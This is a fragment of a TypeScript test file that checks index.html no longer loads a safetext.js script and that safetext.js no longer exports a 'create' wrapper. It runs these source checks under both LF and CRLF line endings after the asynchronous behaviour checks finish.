  ok(!/<script\b[^>]*\bsrc\s*=\s*["']?[^"'\s>]*safetext\.js/i.test(read('index.html')), `${tag}: GONE index.html has no script tag that loads safetext.js (any quote or path; one inside an HTML comment fails too: the safe side)`);
  ok(!/\bcreate\b/.test(src('safetext.js').slice(src('safetext.js').lastIndexOf('return {'))), `${tag}: GONE safetext.js exports no create (the window's wrapper)`);
}
/* the source checks run after the behaviour checks that wait (the away strip, the copies), so a mutant at one site fails at that site's own behaviour assert first */
void Promise.all(pending).then(() => { sourceChecks('\n', 'LF'); sourceChecks('\r\n', 'CRLF'); console.log(`test-window-as-sent: ${n} checks passed`); })
  .catch((e: unknown) => { console.error(e); process.exit(1); });
